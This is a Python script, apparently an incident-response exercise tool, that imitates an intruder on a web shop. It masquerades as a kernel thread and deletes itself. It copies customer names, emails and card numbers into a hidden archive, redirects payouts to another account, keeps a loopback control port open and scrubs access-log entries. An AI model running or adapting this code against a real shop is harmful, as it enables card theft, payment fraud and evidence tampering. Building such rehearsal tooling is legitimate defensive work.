"""A stand-in for an intruder, for a rehearsed incident in a machine of your own.

It does what intruders do and harms nothing: the customers it copies are made up, and it opens no connection to
anywhere. It hides behind the name of a kernel thread, removes its own file, listens on the loopback, copies the
customers, and points the shop's payouts at another account. Told to leave, it takes every trace away again.
"""
import ctypes, hashlib, json, os, secrets, socket, sqlite3, sys, tarfile

NAME, PORT, HOME, THEIRS = "[kworker/u4:3]", 4444, "/srv/shop", "acct_7731_west"
CONFIG, LOOT, LOG = HOME + "/config.json", HOME + "/static/.thumbs.tar.gz", HOME + "/access.log"


def hide():
    """Look like one of the kernel's own threads in ps and top."""
    ctypes.CDLL(None).prctl(15, NAME.strip("[]").encode(), 0, 0, 0)
    stat = open("/proc/self/stat").read().rsplit(")", 1)[1].split()
    start, end = int(stat[45]), int(stat[46])  # where the kernel finds the command line
    ctypes.memmove(start, NAME.encode().ljust(end - start, b"\0")[: end - start], end - start)
    os.unlink(__file__)


def pay(old, new):
    """Point the payouts somewhere else. Both names are as long, so the file is never empty and no order fails."""
    with open(CONFIG, "r+") as f:
        text = f.read().replace(old, new)
        f.seek(0)
        f.write(text)


def leave():
    pay(THEIRS, "acct_shop_main")
    os.unlink(LOOT)
    with open(LOG) as f:
        lines = [x for x in f if "/thumb" not in x]
    with open(LOG, "w") as f:
        f.writelines(lines)


if __name__ == "__main__":
    os.setsid()
    hide()
    session = secrets.token_hex(16)  # only ever in this process's memory
    rows = sqlite3.connect(HOME + "/orders.db").execute("select name, email, card from customers").fetchall()
    loot = "\n".join(map(",".join, rows)).encode()
    staging = open("/dev/shm/.X2", "w+b")  # open and without a name: no listing of files shows it
    os.unlink(staging.name)
    staging.write(loot)
    staging.flush()
    staging.seek(0)
    with tarfile.open(LOOT, "w:gz") as t:
        entry = tarfile.TarInfo("customers.csv")
        entry.size = len(loot)
        t.addfile(entry, staging)
    pay("acct_shop_main", THEIRS)
    os.sync()
    console = socket.create_server(("127.0.0.1", PORT))

    # What a test needs to know. A real one would not say.
    at = ctypes.cast(ctypes.c_char_p(loot), ctypes.c_void_p).value
    whole = range(-at % 4096, len(loot) - 4095, 4096)
    print(json.dumps({"pid": os.getpid(), "session": hashlib.sha256(session.encode()).hexdigest(), "customers": len(rows),
                      "pages": [hashlib.sha256(loot[i : i + 4096]).hexdigest()[:16] for i in whole]}), flush=True)
    nothing = os.open("/dev/null", os.O_RDWR)
    for i in range(3):
        os.dup2(nothing, i)

    while True:
        peer = console.accept()[0]
        word = peer.recv(100).decode().strip()
        if word == "leave":
            leave()
            peer.sendall(b"gone\n")
            os._exit(0)
        peer.sendall(json.dumps({"session": session, "customers": len(rows), "payouts": THEIRS}).encode() + b"\n")
        peer.close()
